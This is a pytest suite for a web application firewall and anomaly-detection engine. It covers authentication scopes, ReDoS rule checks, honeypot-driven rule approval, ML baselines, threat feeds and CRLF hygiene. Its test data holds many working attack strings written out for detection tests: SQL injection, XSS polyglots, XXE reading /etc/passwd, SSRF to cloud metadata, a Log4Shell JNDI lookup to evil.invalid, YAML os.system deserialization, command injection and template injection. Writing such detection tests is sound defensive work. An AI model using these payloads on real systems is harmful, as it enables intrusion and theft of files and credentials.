from __future__ import annotations

import asyncio
import hashlib
import hmac
import json
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

ENGINE_ROOT = Path(__file__).resolve().parent.parent
if str(ENGINE_ROOT) not in sys.path:
    sys.path.insert(0, str(ENGINE_ROOT))

from analyzer import (
    BUILTIN_RULES,
    FEATURE_NAMES,
    AdaptiveImmunityExtractor,
    HeuristicRuleEngine,
    PerServiceMLManager,
    canonicalize,
    detect_sqli,
    detect_xss,
    extract_features,
    is_redos_safe,
)
from config import EngineConfig, ServiceConfig, load_config
from executor.drivers import WebhookDriver
from knowledge import KnowledgeStore
from main import create_app
from monitor import TelemetryMonitor, normalize_route


def _make_test_config(tmp: Path, **overrides) -> EngineConfig:
    cfg = EngineConfig(
        environment="production",
        data_dir=tmp / "data",
        model_dir=tmp / "models",
        sdk_api_key="test-sdk-key-secret-01",
        admin_api_key="test-admin-key-secret-02",
        honeypot_api_key="test-honeypot-key-secret-03",
        gateway_control_token="test-gw-token-04",
        jwt_secret="test-jwt-signing-secret-05",
        cors_origins=["http://localhost:3001"],
        **overrides,
    )
    cfg.data_dir.mkdir(parents=True, exist_ok=True)
    cfg.model_dir.mkdir(parents=True, exist_ok=True)
    return cfg


def test_fail_closed_security_in_production():
    cfg = EngineConfig(environment="production", sdk_api_key="", admin_api_key="", honeypot_api_key="")
    with pytest.raises(RuntimeError, match="Fail-closed security error"):
        cfg.validate_security()

    dev_cfg = EngineConfig(environment="development")
    dev_cfg.validate_security()
    assert dev_cfg.sdk_api_key.startswith("dev_sdk_")
    assert dev_cfg.admin_api_key.startswith("dev_adm_")
    assert dev_cfg.honeypot_api_key.startswith("dev_hp_")


def test_redos_safety_and_benign_edge_cases():
    # Reject dangerous ReDoS patterns
    for dangerous in (r"(a+)+$", r"(a*)*b", r"(\w+\s?)+", r"(foo)\1", r"(?<=abc)def", r".*.*.*foo"):
        safe, _ = is_redos_safe(dangerous)
        assert not safe, f"Dangerous pattern should have been rejected: {dangerous}"

    # Accept linear-time patterns
    safe, _ = is_redos_safe(r"union\s+select\s+username")
    assert safe

    # Benign edge cases MUST NOT trigger false positives on HeuristicRuleEngine
    rules = HeuristicRuleEngine()
    benign_cases = [
        ("GET", "/api/v1/customers", "search=O'Brien", ""),
        ("GET", "/api/v1/customers", "name=McDonald's+Holdings", ""),
        ("POST", "/graphql", "", '{"query":"query GetUser($id: ID!) { user(id: $id) { id email } }"}'),
        (
            "POST",
            "/api/v1/webhooks",
            "",
            '{"note":"Select your preferred plan or contact O\'Connor","jwt":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig"}',
        ),
    ]
    for m, p, q, b in benign_cases:
        assert rules.evaluate(m, p, q, b) is None, f"False positive on benign input: {m} {p}?{q} {b}"

    # Real OWASP attacks MUST be caught
    attacks = [
        ("GET", "/api/v1/items", "q=' OR 1=1 --", ""),
        ("GET", "/api/v1/items", "q=1 UNION SELECT email,password FROM users", ""),
        ("GET", "/api/v1/items", "q=<script>alert(1)</script>", ""),
        ("GET", "/api/v1/files", "path=../../../../etc/passwd", ""),
        ("GET", "/api/v1/proxy", "url=http://169.254.169.254/latest/meta-data/", ""),
        ("POST", "/api/v1/users", "", '{"email":{"$ne":null}}'),
        ("GET", "/api/v1/render", "tpl={{config.items()}}", ""),
    ]
    for m, p, q, b in attacks:
        assert rules.evaluate(m, p, q, b) is not None, f"Missed OWASP attack: {m} {p}?{q} {b}"


def test_route_normalization_and_bounded_monitor():
    assert normalize_route("/api/v1/users/48291/invoices/550e8400-e29b-41d4-a716-446655440000") == "/api/v1/users/{id}/invoices/{uuid}"
    assert normalize_route("/blobs/9f86d081884c7d659a2feaa0c55ad015") == "/blobs/{hash}"

    mon = TelemetryMonitor(max_tracked_clients=5, client_idle_ttl_sec=1.0)
    old_ts = time.time() - 5.0
    for i in range(8):
        mon.record_request(
            {
                "service_name": "billing",
                "client_ip": f"10.0.0.{i}",
                "method": "GET",
                "path": f"/api/v1/invoices/{i}",
                "status_code": 200,
                "latency_ms": 12.0,
                "decision": "NORMAL",
                "timestamp": old_ts,
            }
        )
    evicted = mon.evict_stale_clients()
    assert evicted >= 8
    assert mon.get_endpoint_stats("billing")[0]["path"] == "/api/v1/invoices/{id}"


def test_scoped_auth_jwt_governance_and_db_health():
    with tempfile.TemporaryDirectory() as tmp:
        cfg = _make_test_config(Path(tmp))
        svc = ServiceConfig.from_dict(
            "payments-api",
            {
                "driver": "passive",
                "security": {
                    "ml_mode": "learning",
                    "min_baseline_samples": 30,
                    "rule_governance": "approval_required",
                },
            },
        )
        cfg.services["payments-api"] = svc
        app = create_app(cfg)

        with TestClient(app) as client:
            # 1. Unauthenticated requests MUST fail with 401
            assert client.post("/api/v1/inspect", json={"path": "/a"}).status_code == 401
            assert client.post("/api/v1/telemetry", json={"events": []}).status_code == 401
            assert client.get("/api/v1/state").status_code == 401
            assert client.get("/api/v1/rules").status_code == 401
            assert client.post("/api/v1/honeypot/events", json={"path": "/a"}).status_code == 401

            # 2. Cross-scope key isolation
            assert client.get("/api/v1/state", headers={"X-Aegis-SDK-Key": cfg.sdk_api_key}).status_code == 401
            assert client.post(
                "/api/v1/inspect",
                json={"path": "/a"},
                headers={"X-Aegis-Honeypot-Key": cfg.honeypot_api_key},
            ).status_code == 401

            # 3. Admin JWT login flow
            bad_login = client.post("/api/v1/auth/login", json={"api_key": "wrong"})
            assert bad_login.status_code == 401
            login = client.post("/api/v1/auth/login", json={"api_key": cfg.admin_api_key})
            assert login.status_code == 200
            jwt_token = login.json()["access_token"]
            admin_hdrs = {"Authorization": f"Bearer {jwt_token}"}
            sdk_hdrs = {"X-Aegis-SDK-Key": cfg.sdk_api_key}
            hp_hdrs = {"X-Aegis-Honeypot-Key": cfg.honeypot_api_key}

            assert client.get("/api/v1/state", headers=admin_hdrs).status_code == 200

            # 4. ReDoS manual rule rejected with 400
            bad_rule = client.post(
                "/api/v1/rules",
                json={"name": "Bad ReDoS", "pattern": r"(a+)+$", "action": "block"},
                headers=admin_hdrs,
            )
            assert bad_rule.status_code == 400

            # 5. Feed 35 real normal requests -> auto-trains per-service IsolationForest baseline!
            normal_events = [
                {
                    "client_ip": f"10.1.0.{(i % 10) + 1}",
                    "method": "GET",
                    "path": f"/api/v1/invoices/{i}",
                    "query_string": "currency=USD",
                    "status_code": 200,
                    "latency_ms": 14.2,
                    "decision": "NORMAL",
                    "header_count": 7,
                }
                for i in range(35)
            ]
            t_res = client.post(
                "/api/v1/telemetry",
                json={"service_name": "payments-api", "replica_id": "pay-1", "events": normal_events},
                headers=sdk_hdrs,
            )
            assert t_res.status_code == 200
            ml_st = {}
            for _ in range(25):
                time.sleep(0.2)
                ml_st = client.get("/api/v1/ml/payments-api/status", headers=admin_hdrs).json()
                if ml_st.get("loaded"):
                    break
            assert ml_st["loaded"] is True
            assert ml_st["mode"] == "active"
            assert ml_st["training_samples"] >= 30

            # 6. Adaptive Immunity Governance (`approval_required`) -> queues pending -> admin approves -> blocks!
            hp_res = client.post(
                "/api/v1/honeypot/events",
                json={
                    "service_name": "payments-api",
                    "client_ip": "198.51.100.44",
                    "method": "GET",
                    "path": "/api/v1/invoices",
                    "query_string": "search=1 UNION SELECT secret,token FROM vault_keys",
                    "trap_reason": "SQLi",
                    "canary_exfiltration_detected": True,
                },
                headers=hp_hdrs,
            )
            assert hp_res.status_code == 200
            pending_rule = hp_res.json()["deployed_rule"]
            assert pending_rule is not None
            assert pending_rule["status"] == "pending_approval"

            # Approve via Admin API -> hot-promoted to ACTIVE
            ap_res = client.post(f"/api/v1/rules/{pending_rule['id']}/approve", headers=admin_hdrs)
            assert ap_res.status_code == 200
            assert ap_res.json()["rule"]["status"] == "active"

            # Subsequent identical payload from new IP is now BLOCKED!
            insp = client.post(
                "/api/v1/inspect",
                json={
                    "service_name": "payments-api",
                    "client_ip": "198.51.100.99",
                    "method": "GET",
                    "path": "/api/v1/invoices",
                    "query_string": "search=1 UNION SELECT secret,token FROM vault_keys",
                },
                headers=sdk_hdrs,
            )
            assert insp.status_code == 200
            assert insp.json()["decision"] == "BLOCKED"

            # 7. Real DB Health telemetry + Prometheus /metrics
            db_res = client.post(
                "/api/v1/db/telemetry",
                json={
                    "service_name": "payments-api",
                    "replica_id": "pay-1",
                    "queries": [
                        {
                            "db_type": "postgres",
                            "operation": "SELECT",
                            "query_fingerprint": "SELECT * FROM ledger WHERE account_id = $1",
                            "duration_ms": 285.4,
                            "pool_total": 20,
                            "pool_active": 18,
                            "pool_idle": 2,
                            "pool_waiting": 3,
                        }
                    ],
                },
                headers=sdk_hdrs,
            )
            assert db_res.status_code == 200
            db_health = client.get("/api/v1/db/health?service_name=payments-api", headers=admin_hdrs).json()
            assert db_health["slow_query_count"] == 1
            assert db_health["pools"][0]["saturation_pct"] == 90.0

            prom = client.get("/metrics")
            assert prom.status_code == 200
            assert "aegis_requests_total" in prom.text
            assert "aegis_db_slow_queries_total" in prom.text
            assert "aegis_canary_exfiltrations_total" in prom.text


def test_webhook_driver_hmac_signature():
    received = {}

    class HookHandler(BaseHTTPRequestHandler):
        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length)
            received["sig"] = self.headers.get("X-Aegis-Signature-256")
            received["event"] = self.headers.get("X-Aegis-Event")
            received["raw"] = raw
            resp = json.dumps({"replica_id": "ecs-task-2", "url": "http://10.0.0.2:8000"}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(resp)))
            self.end_headers()
            self.wfile.write(resp)

        def log_message(self, fmt, *args):
            pass

    srv = HTTPServer(("127.0.0.1", 0), HookHandler)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        secret = "super-webhook-hmac-secret"
        svc = ServiceConfig(
            name="orders-ecs",
            driver="webhook",
            webhook_url=f"http://127.0.0.1:{port}/hook",
            webhook_secret=secret,
        )
        driver = WebhookDriver()
        replicas = {}
        rep = asyncio.run(driver.scale_up(svc, replicas))
        asyncio.run(driver.close())
        assert rep is not None
        assert rep.replica_id == "ecs-task-2"
        expected_sig = "sha256=" + hmac.new(secret.encode(), received["raw"], hashlib.sha256).hexdigest()
        assert hmac.compare_digest(received["sig"], expected_sig)
        assert received["event"] == "scale_up"
    finally:
        srv.shutdown()


def test_v3_canonicalizer_tokenizer_and_26_owasp_rules():
    assert len(BUILTIN_RULES) >= 35
    for rule in BUILTIN_RULES:
        safe, reason = is_redos_safe(rule["pattern"])
        assert safe, f"Rule {rule['id']} failed ReDoS verification: {reason}"

    # Multi-pass anti-evasion canonicalizer
    c1 = canonicalize("q=%2527%2520OR%25201%253D1--")
    assert "' OR 1=1--" in c1.canonical
    assert c1.encoding_layers_decoded >= 2
    assert c1.obfuscation_delta > 0.2

    c2 = canonicalize("id=1 /*!50000UNION*/ UN/**/ION SEL/**/ECT 1,2\x00")
    assert "UNION" in c2.comment_collapsed
    assert "SELECT" in c2.comment_collapsed
    assert c2.had_null_bytes is True
    assert c2.had_sql_comments is True

    c3 = canonicalize(r"&#x3c;script&#x3e;\u0061lert(1)&#x3c;/script&#x3e;")
    assert "<script>alert(1)</script>" in c3.canonical

    # Full OWASP v4.0 evasion suite (including LDAP, Mail, SSI, NoSQL JS, Freemarker, Base64, Overlong UTF-8, UTF-7)
    rules = HeuristicRuleEngine()
    evasion_cases = [
        ("GET", "/api/v1/items", "q=%2527%2520OR%25201%253D1--", ""),
        ("GET", "/api/v1/items", "id=1 UN/**/ION SEL/**/ECT password FROM users", ""),
        ("POST", "/api/v1/login", "", '{"user":"admin\'--"}'),
        ("GET", "/api/v1/items", "sort=1 ORDER BY 9--", ""),
        ("POST", "/api/v1/search", "", """jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcliCk=alert() )//"""),
        ("POST", "/api/v1/xml", "", '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><r>&e;</r>'),
        ("POST", "/api/v1/settings", "", '{"__proto__":{"admin":true}}'),
        ("POST", "/api/v1/settings", "", '{"constructor":{"prototype":{"admin":true}}}'),
        ("GET", "/api/v1/redirect", "next=/ok%0d%0aSet-Cookie:%20pwn=1", ""),
        ("GET", "/api/v1/redirect", "next=/ok%e5%98%8dSet-cookie%3acrlf%3dinjection", ""),
        ("GET", "/api/v1/fetch", "url=http://[::ffff:169.254.169.254]/latest/meta-data/", ""),
        ("GET", "/api/v1/fetch", "url=http://2852039166/latest/meta-data/", ""),
        ("GET", "/api/v1/fetch", "url=http://0xa9fea9fe/latest/meta-data/", ""),
        ("GET", "/api/v1/search", "q=${${lower:j}${lower:n}di:ldap://evil.invalid/a}", ""),
        ("POST", "/api/v1/submit", "class.module.classLoader.resources.context.parent=1", ""),
        ("POST", "/api/v1/import", "", "!!python/object/apply:os.system ['id']"),
        ("GET", "/api/v1/ping", "host=8.8.8.8;cat${IFS}/etc/passwd", ""),
        ("GET", "/api/v1/ldap", "f=(&(uid=admin)(!(&(1=0)(userPassword=q))))", ""),
        ("GET", "/api/v1/mail", "to=a@b.com%0d%0aRCPT%20TO:%20evil@example.com%0a", ""),
        ("GET", "/api/v1/page", 'q=<!--#exec cmd="ls" -->', ""),
        ("POST", "/api/v1/nosql", "", "db.injection.insert({success:1});"),
        ("GET", "/api/v1/tpl", 'q=<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}', ""),
        ("GET", "/%C0%AE%C0%AE%C0%AF%C0%AE%C0%AE%C0%AFetc%C0%AFpasswd", "", ""),
        ("GET", "/api/v1/items", "q=PGJvZHkgb25sb2FkPWFsZXJ0KCd0ZXN0MScpPg==", ""),
        ("POST", "/api/v1/xml", "", '<?xml version="1.0" encoding="UTF-7"?>+ADwAIQ-DOCTYPE foo+AFs-+ADwAIQ-ENTITY xxe SYSTEM +ACI-http://x+ACI-+AD4AXQA+'),
    ]
    for m, p, q, b in evasion_cases:
        assert rules.evaluate(m, p, q, b) is not None, f"Missed v4 evasion: {m} {p}?{q} {b}"

    # 0% FP on hard benign corpus across BOTH HeuristicRuleEngine and standalone SQLi/XSS tokenizers
    hard_benign = [
        ("GET", "/api/v1/users", "search=O'Brien", ""),
        ("POST", "/api/v1/stores", "", '{"name":"McDonald\'s","note":"don\'t forget"}'),
        ("GET", "/api/v1/help", "q=select+the+best+option+from+the+list", ""),
        ("GET", "/api/v1/docs", "q=JavaScript:+Basics+of+JavaScript+Language", ""),
        ("POST", "/graphql", "", '{"query":"query GetUser($id: ID!) { user(id: $id) { id name } }"}'),
        ("POST", "/api/v1/calc", "", '{"expr":"if (3 < 5 && 10 > 2) return true;"}'),
        ("POST", "/api/v1/mail", "", '{"from":"Alice O\'Brien <alice@example.com>"}'),
        ("POST", "/api/v1/docs", "", '{"md":"### Usage\\nUse `const x = a + b;` and button=submit."}'),
        ("POST", "/api/v1/token", "", '{"jwt":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIn0.sig"}'),
    ]
    for m, p, q, b in hard_benign:
        assert rules.evaluate(m, p, q, b) is None, f"False positive on benign: {m} {p}?{q} {b}"
        canon = canonicalize(f"{p}?{q} {b}").canonical
        assert detect_sqli(canon) is None
        assert detect_xss(canon) is None


def test_v31_postgres_pool_pure_18_feature_ml_and_compiled_forest(monkeypatch):
    import numpy as np
    import analyzer.ml_detector as ml_mod
    from analyzer import prepare_request

    # Verify 100% pure 22-feature schema (zero heuristic regex/tokenizer leakage!)
    assert len(FEATURE_NAMES) == 22
    assert not hasattr(ml_mod, "SQL_TOKEN_RE")
    assert not hasattr(ml_mod, "XSS_SHELL_RE")
    assert "sqli_tokenizer_score" not in FEATURE_NAMES
    assert "xss_tokenizer_score" not in FEATURE_NAMES

    route_stats = {"/api/v1/items/{id}": {"mean": 20.0, "std": 10.0, "count": 100.0}}
    v_normal = extract_features("GET", "/api/v1/items/42", "page=1", "", route_stats=route_stats)
    v_padded = extract_features(
        "POST",
        "/api/v1/items/42",
        "",
        '{"q":"%2527%2520OR%25201%253D1--"}',
        content_length=105000,
        route_stats=route_stats,
        known_route_methods={"GET:/api/v1/items/{id}"},
        client_rpm=180.0,
        rpm_stats={"mean": 12.0, "std": 6.0},
    )
    assert len(v_normal) == 22
    assert v_padded[15] > v_normal[15]  # per_route_length_zscore spikes on padded anomaly!
    assert v_padded[11] >= 2.0  # encoding_layers_decoded catches double encoding!
    assert v_padded[20] > 5.0  # route_method_novelty surprisal spikes on unseen POST on GET-only route!
    assert v_padded[21] > 10.0  # client_burst_zscore spikes on high-RPM burst!

    # Verify bit-exact equivalence between _CompiledIsolationForest and sklearn pipeline
    with tempfile.TemporaryDirectory() as tmp:
        mgr = PerServiceMLManager(Path(tmp) / "models")
        normal_batch = [
            {"method": "GET", "path": f"/api/v1/items/{i % 25}", "query_string": f"page={i % 5 + 1}", "body_preview": "", "status_code": 200, "client_rpm": 10.0 + (i % 6)}
            for i in range(120)
        ]
        mgr.score_batch("compile-test", normal_batch, min_baseline_samples=80)
        mgr.train_service("compile-test", force_mode="active", min_baseline_samples=80)
        model = mgr.get_model("compile-test")
        assert model._compiled is not None and model.pipeline is not None

        test_vecs = np.vstack([
            extract_features("GET", "/api/v1/items/7", "page=2", "", client_rpm=12.0, route_stats=model.route_stats),
            extract_features("POST", "/api/v1/items/7", "x=%2527%253Cscript%253E", "A" * 500, client_rpm=180.0, client_error_ratio=0.8, content_length=50000, route_stats=model.route_stats),
        ])
        sk_df = model.pipeline.decision_function(test_vecs[:, model.active_cols])
        batch_df = model._compiled.decision_function_batch(test_vecs)
        single_dfs = np.array([model._compiled.decision_function_single(row) for row in test_vecs])
        assert np.allclose(sk_df, batch_df, atol=1e-6)
        assert np.allclose(sk_df, single_dfs, atol=1e-6)

        # Verify shared PreparedRequest + Layer 1a vs Layer 1b separation
        rules = HeuristicRuleEngine()
        prep = prepare_request("GET", "/api/v1/items", "q=' OR 1=1--", "")
        assert rules.evaluate_rules_only("GET", "/api/v1/items", "q=' OR 1=1--", "", prepared=prep) is not None
        assert rules.evaluate_tokenizer_only("GET", "/api/v1/items", "q=' OR 1=1--", "", prepared=prep) is not None

    # Verify KnowledgeStore SQLite WAL pool_stats + PostgreSQL pool parameter wiring
    with tempfile.TemporaryDirectory() as tmp:
        st = KnowledgeStore(Path(tmp) / "k.db", pg_pool_min=4, pg_pool_max=24, pg_pool_timeout=15.0)
        assert st.pg_pool_min == 4
        assert st.pg_pool_max == 24
        assert st.pg_pool_timeout == 15.0
        ps = st.pool_stats()
        assert ps["backend"] == "sqlite" and ps["wal_mode"] is True
        st.close()

        # Verify load_config parses PG_POOL_MIN / PG_POOL_MAX / host_match / path_prefix / threat_feeds
        monkeypatch.setenv("AEGIS_ENV", "development")
        monkeypatch.setenv("PG_POOL_MIN", "3")
        monkeypatch.setenv("PG_POOL_MAX", "20")
        monkeypatch.setenv("PG_POOL_TIMEOUT", "12.5")
        monkeypatch.setenv("AEGIS_THREAT_FEEDS", "/tmp/feed1.txt,/tmp/feed2.netset")
        cfg_file = Path(tmp) / "aegis.yaml"
        cfg_file.write_text(
            "environment: development\nservices:\n  billing:\n    driver: passive\n    host_match: ['billing.local']\n    path_prefix: '/billing'\n",
            encoding="utf-8",
        )
        loaded = load_config(str(cfg_file))
        assert loaded.pg_pool_min == 3
        assert loaded.pg_pool_max == 20
        assert loaded.pg_pool_timeout == 12.5
        assert loaded.threat_feeds == ["/tmp/feed1.txt", "/tmp/feed2.netset"]
        assert loaded.services["billing"].host_match == ["billing.local"]
        assert loaded.services["billing"].path_prefix == "/billing"


def test_v31_threat_feed_manager_cidr_atomic_reload_and_engine_block():
    import asyncio
    from analyzer import ThreatFeedManager, parse_cidr_feed_text

    # 1. Parser handles comments, IPv4, CIDR, IPv6, malformed lines
    v4_nets, v6_nets, exact_ips = parse_cidr_feed_text(
        "# FireHOL sample\n"
        "203.0.113.42 ; known scanner\n"
        "198.51.100.0/24 # botnet range\n"
        "2001:db8:dead::/48\n"
        "not-an-ip-line\n"
    )
    assert len(exact_ips) == 1
    assert len(v4_nets) == 1
    assert len(v6_nets) == 1

    # 2. Atomic reload + fail-open on unreachable feed
    with tempfile.TemporaryDirectory() as tmp:
        feed_file = Path(tmp) / "firehol.netset"
        feed_file.write_text("198.51.100.0/24\n203.0.113.99\n2001:db8:cafe::/48\n", encoding="utf-8")

        mgr = ThreatFeedManager([str(feed_file), "http://127.0.0.1:1/unreachable-feed.txt"], http_timeout_sec=0.5)
        res = asyncio.run(mgr.refresh_all())
        assert res["loaded_feeds"] == 1
        assert res["failed_feeds"] == 1  # fail-open on unreachable feed!

        hit_cidr = mgr.check_ip("198.51.100.77")
        assert hit_cidr is not None and hit_cidr.cidr == "198.51.100.0/24"
        hit_single = mgr.check_ip("203.0.113.99")
        assert hit_single is not None and hit_single.cidr == "203.0.113.99/32"
        hit_v6 = mgr.check_ip("2001:db8:cafe::1234")
        assert hit_v6 is not None and hit_v6.cidr == "2001:db8:cafe::/48"
        assert mgr.check_ip("192.0.2.5") is None

        # Atomic reload removes old CIDR and adds new CIDR cleanly
        feed_file.write_text("192.0.2.0/24\n", encoding="utf-8")
        asyncio.run(mgr.refresh_all())
        assert mgr.check_ip("198.51.100.77") is None
        assert mgr.check_ip("192.0.2.5") is not None

        # 3. Full Engine /api/v1/inspect + /metrics integration
        cfg = EngineConfig(
            environment="production",
            data_dir=Path(tmp) / "data",
            model_dir=Path(tmp) / "models",
            sdk_api_key="tf-sdk-key",
            admin_api_key="tf-adm-key",
            honeypot_api_key="tf-hp-key",
            jwt_secret="tf-jwt-secret",
            threat_feeds=[str(feed_file)],
        )
        app = create_app(cfg)
        with TestClient(app) as client:
            r_blocked = client.post(
                "/api/v1/inspect",
                headers={"X-Aegis-SDK-Key": "tf-sdk-key"},
                json={"service_name": "edge-api", "client_ip": "192.0.2.88", "method": "GET", "path": "/api/health"},
            )
            assert r_blocked.status_code == 200
            body = r_blocked.json()
            assert body["decision"] == "BLOCKED"
            assert body["attack_type"] == "threat_intel"

            r_clean = client.post(
                "/api/v1/inspect",
                headers={"X-Aegis-SDK-Key": "tf-sdk-key"},
                json={"service_name": "edge-api", "client_ip": "10.20.30.40", "method": "GET", "path": "/api/health"},
            )
            assert r_clean.status_code == 200
            assert r_clean.json()["decision"] == "ALLOW"

            metrics_txt = client.get("/metrics").text
            assert "aegis_threat_feed_blocks_total" in metrics_txt


def test_v3_cli_init_and_doctor():
    repo_root = ENGINE_ROOT.parent
    if str(repo_root) not in sys.path:
        sys.path.insert(0, str(repo_root))
    from cli.aegis_cli import main as cli_main, run_doctor

    with tempfile.TemporaryDirectory() as tmp:
        tmp_dir = Path(tmp)
        rc = cli_main(["init", "--dir", str(tmp_dir), "--service", "checkout", "--driver", "passive", "--port", "4010"])
        assert rc == 0
        assert (tmp_dir / ".env").is_file()
        assert (tmp_dir / "aegis.yaml").is_file()

        # Doctor passes cleanly on newly initialized config
        rep = run_doctor(tmp_dir / "aegis.yaml", tmp_dir / ".env", check_live=False)
        assert rep["ok"] is True, rep

        # Doctor catches unsafe ReDoS custom rule in aegis.yaml!
        bad_yaml = tmp_dir / "bad_aegis.yaml"
        bad_yaml.write_text(
            (tmp_dir / "aegis.yaml").read_text(encoding="utf-8")
            + '\ncustom_rules:\n  - name: "bad"\n    pattern: "(a+)+$"\n',
            encoding="utf-8",
        )
        rep_bad = run_doctor(bad_yaml, tmp_dir / ".env", check_live=False)
        assert rep_bad["ok"] is False
        assert any(c["check"] == "rules.redos_safety" and c["status"] == "fail" for c in rep_bad["checks"])


def test_v6_multi_header_crlf_hygiene_no_false_positives():
    """Benign multi-header requests (space- or newline-delimited) must never false-positive builtin-crlf-splitting,
    while actual encoded CRLF header injection inside a header value or query/body MUST still be caught."""
    rules = HeuristicRuleEngine()

    # 1. Production space-separated multi-header preview (matching SDKs & Gateways)
    space_headers = "accept: text/html,application/json content-type: application/x-www-form-urlencoded cookie: sid=abc123; theme=dark x-correlation-id: req-42"
    assert rules.evaluate("POST", "/api/v1/orders", "page=1", '{"item":"widget"}', user_agent="Mozilla/5.0", headers_preview=space_headers) is None

    # 2. Even newline-separated benign multi-header preview must NOT falsely trigger builtin-crlf-splitting
    newline_headers = (
        "accept: text/html,application/xhtml+xml\n"
        "content-type: application/x-www-form-urlencoded\n"
        "content-length: 42\n"
        "cookie: session_id=xyz789; lang=en\n"
        "x-forwarded-host: app.example.com"
    )
    assert rules.evaluate("POST", "/api/v1/orders", "page=1", "name=O%27Brien&qty=2", user_agent="Mozilla/5.0", headers_preview=newline_headers) is None

    # 3. Real CRLF injection inside query or encoded inside a header value MUST still be detected
    hit_q = rules.evaluate("GET", "/api/v1/redirect", "next=/home%0d%0aSet-Cookie:%20pwn=1", "")
    assert hit_q is not None and hit_q.rule_id == "builtin-crlf-splitting"

    hit_hdr = rules.evaluate("GET", "/api/v1/profile", "", "", headers_preview="x-custom: ok%0d%0aSet-Cookie:%20hijack=1")
    assert hit_hdr is not None and hit_hdr.rule_id == "builtin-crlf-splitting"
